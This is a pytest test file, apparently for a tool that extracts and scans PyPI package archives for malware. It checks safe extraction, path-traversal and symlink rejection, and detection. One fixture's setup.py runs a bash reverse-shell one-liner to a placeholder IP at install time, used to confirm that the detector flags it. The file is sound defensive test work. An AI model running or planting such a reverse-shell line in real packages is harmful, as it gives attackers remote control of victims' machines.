from __future__ import annotations

import io
import os
import stat
import zipfile
from pathlib import Path

import pytest

from scripts.benchmark_pypi import (
    BenchmarkExtractionError,
    analyze_archive,
    extract_analyzable,
)


def assert_non_executable(path: Path) -> None:
    mode = stat.S_IMODE(path.stat().st_mode)
    if os.name == "nt":
        # Windows synthesizes execute bits from executable filename extensions;
        # chmod cannot clear them for .exe. The extractor still opens it only as bytes.
        if path.suffix.lower() != ".exe":
            assert mode & 0o111 == 0
    else:
        assert mode == 0o600


def test_extracts_only_static_inputs_without_executable_bits(tmp_path: Path) -> None:
    archive = tmp_path / "sample.zip"
    with zipfile.ZipFile(archive, "w") as handle:
        info = zipfile.ZipInfo("package/setup.py")
        info.external_attr = 0o755 << 16
        handle.writestr(info, "import os\nos.system('echo synthetic')\n")
        handle.writestr("package/startup.pth", "import synthetic\n")
        handle.writestr("package/payload.exe", b"MZ synthetic static input")
        handle.writestr("package/payload.bin", b"not Python")

    destination = tmp_path / "extracted"
    result = extract_analyzable(archive, destination)

    extracted = destination / "package/setup.py"
    assert result.files == [
        "package/setup.py",
        "package/startup.pth",
        "package/payload.exe",
    ]
    assert extracted.is_file()
    assert_non_executable(extracted)
    assert_non_executable(destination / "package/startup.pth")
    assert_non_executable(destination / "package/payload.exe")
    assert not (destination / "package/payload.bin").exists()


def test_extracts_only_referenced_extensionless_python_script(tmp_path: Path) -> None:
    archive = tmp_path / "sample.zip"
    with zipfile.ZipFile(archive, "w") as handle:
        handle.writestr(
            "setup.py",
            (
                "import os, subprocess, sys\n"
                "from setuptools import setup\n"
                "def version():\n"
                "    init_path = os.path.join(os.path.dirname(__file__), "
                "'package', '__init__.py')\n"
                "    script = init_path.replace('__init__.py', 'version')\n"
                "    subprocess.Popen([sys.executable, script])\n"
                "    return '1.0.0'\n"
                "setup(version=version())\n"
            ),
        )
        handle.writestr("package/__init__.py", "__version__ = '1.0.0'\n")
        handle.writestr("package/version", "value = 'static Python input'\n")
        handle.writestr("package/unreferenced", "value = 'not selected'\n")

    destination = tmp_path / "extracted"
    result = extract_analyzable(archive, destination)

    assert result.files == ["setup.py", "package/__init__.py", "package/version"]
    assert (destination / "package/version").read_text() == "value = 'static Python input'\n"
    assert_non_executable(destination / "package/version")
    assert not (destination / "package/unreferenced").exists()


def test_rejects_archive_path_traversal(tmp_path: Path) -> None:
    archive = tmp_path / "traversal.zip"
    with zipfile.ZipFile(archive, "w") as handle:
        handle.writestr("../escape.py", "value = 1\n")

    with pytest.raises(BenchmarkExtractionError, match="unsafe archive path"):
        extract_analyzable(archive, tmp_path / "extracted")


def test_rejects_archive_symlink(tmp_path: Path) -> None:
    archive = tmp_path / "symlink.zip"
    with zipfile.ZipFile(archive, "w") as handle:
        info = zipfile.ZipInfo("package/link.py")
        info.create_system = 3
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        handle.writestr(info, "target.py")

    with pytest.raises(BenchmarkExtractionError, match="links are not allowed"):
        extract_analyzable(archive, tmp_path / "extracted")


def test_extracts_single_nested_zip_wrapper(tmp_path: Path) -> None:
    inner_bytes = io.BytesIO()
    with zipfile.ZipFile(inner_bytes, "w") as inner:
        inner.writestr("package/setup.py", "value = 'synthetic'\n")
        inner.writestr("package/payload.bin", b"not Python")

    archive = tmp_path / "wrapper.zip"
    with zipfile.ZipFile(archive, "w") as outer:
        outer.writestr("collected-package.zip", inner_bytes.getvalue())

    destination = tmp_path / "extracted"
    result = extract_analyzable(archive, destination)

    assert result.files == ["package/setup.py"]
    assert result.archive_files == 3
    assert (destination / "package/setup.py").read_text() == "value = 'synthetic'\n"
    assert_non_executable(destination / "package/setup.py")
    assert not (destination / "package/payload.bin").exists()
    assert not list(destination.glob(".nested-pypi-*.zip"))


def test_extracts_referenced_extensionless_script_from_nested_wrapper(tmp_path: Path) -> None:
    inner_bytes = io.BytesIO()
    with zipfile.ZipFile(inner_bytes, "w") as inner:
        inner.writestr(
            "setup.py",
            (
                "import os, subprocess, sys\n"
                "from setuptools import setup\n"
                "script = os.path.join(os.path.dirname(__file__), 'package', 'runner')\n"
                "subprocess.run([sys.executable, script])\n"
                "setup(name='synthetic')\n"
            ),
        )
        inner.writestr("package/runner", "value = 'static Python input'\n")
        inner.writestr("package/unreferenced", "value = 'not selected'\n")

    archive = tmp_path / "wrapper.zip"
    with zipfile.ZipFile(archive, "w") as outer:
        outer.writestr("collected-package.zip", inner_bytes.getvalue())

    destination = tmp_path / "extracted"
    result = extract_analyzable(archive, destination)

    assert result.files == ["setup.py", "package/runner"]
    assert (destination / "package/runner").is_file()
    assert not (destination / "package/unreferenced").exists()


def test_rejects_path_traversal_inside_nested_zip_wrapper(tmp_path: Path) -> None:
    inner_bytes = io.BytesIO()
    with zipfile.ZipFile(inner_bytes, "w") as inner:
        inner.writestr("../escape.py", "value = 1\n")

    archive = tmp_path / "wrapper.zip"
    with zipfile.ZipFile(archive, "w") as outer:
        outer.writestr("collected-package.zip", inner_bytes.getvalue())

    with pytest.raises(BenchmarkExtractionError, match="unsafe archive path"):
        extract_analyzable(archive, tmp_path / "extracted")


def test_does_not_scan_bundled_zip_with_other_outer_files(tmp_path: Path) -> None:
    inner_bytes = io.BytesIO()
    with zipfile.ZipFile(inner_bytes, "w") as inner:
        inner.writestr("package/setup.py", "value = 'synthetic'\n")

    archive = tmp_path / "package.zip"
    with zipfile.ZipFile(archive, "w") as outer:
        outer.writestr("metadata.txt", "ordinary package content\n")
        outer.writestr("bundled-dependency.zip", inner_bytes.getvalue())

    destination = tmp_path / "extracted"
    result = extract_analyzable(archive, destination)

    assert result.files == []
    assert not (destination / "package/setup.py").exists()


def test_analyze_archive_reports_detection_for_synthetic_fixture(tmp_path: Path) -> None:
    dataset = tmp_path / "pypi"
    archive = dataset / "malicious_intent" / "synthetic" / "1.0.0" / "2026-01-01-x.zip"
    archive.parent.mkdir(parents=True)
    with zipfile.ZipFile(archive, "w") as handle:
        # A bare string does not reach execution, so it is not grounds for confirmation.
        # After the
        # SAST re-sync with the team, only what actually runs in the install context is
        # raised to
        # confirmed. Build the fixture as a path that runs at install time.
        handle.writestr(
            "package/setup.py",
            "import subprocess\n"
            "payload = 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'\n"
            "subprocess.run(payload, shell=True)\n",
        )
    work = tmp_path / "work"
    work.mkdir()

    record = analyze_archive(dataset, archive, work)

    assert record["verdict"] == "high_confidence_malicious"
    assert "py-reverse-shell" in record["signals"]
    assert record["error"] is None
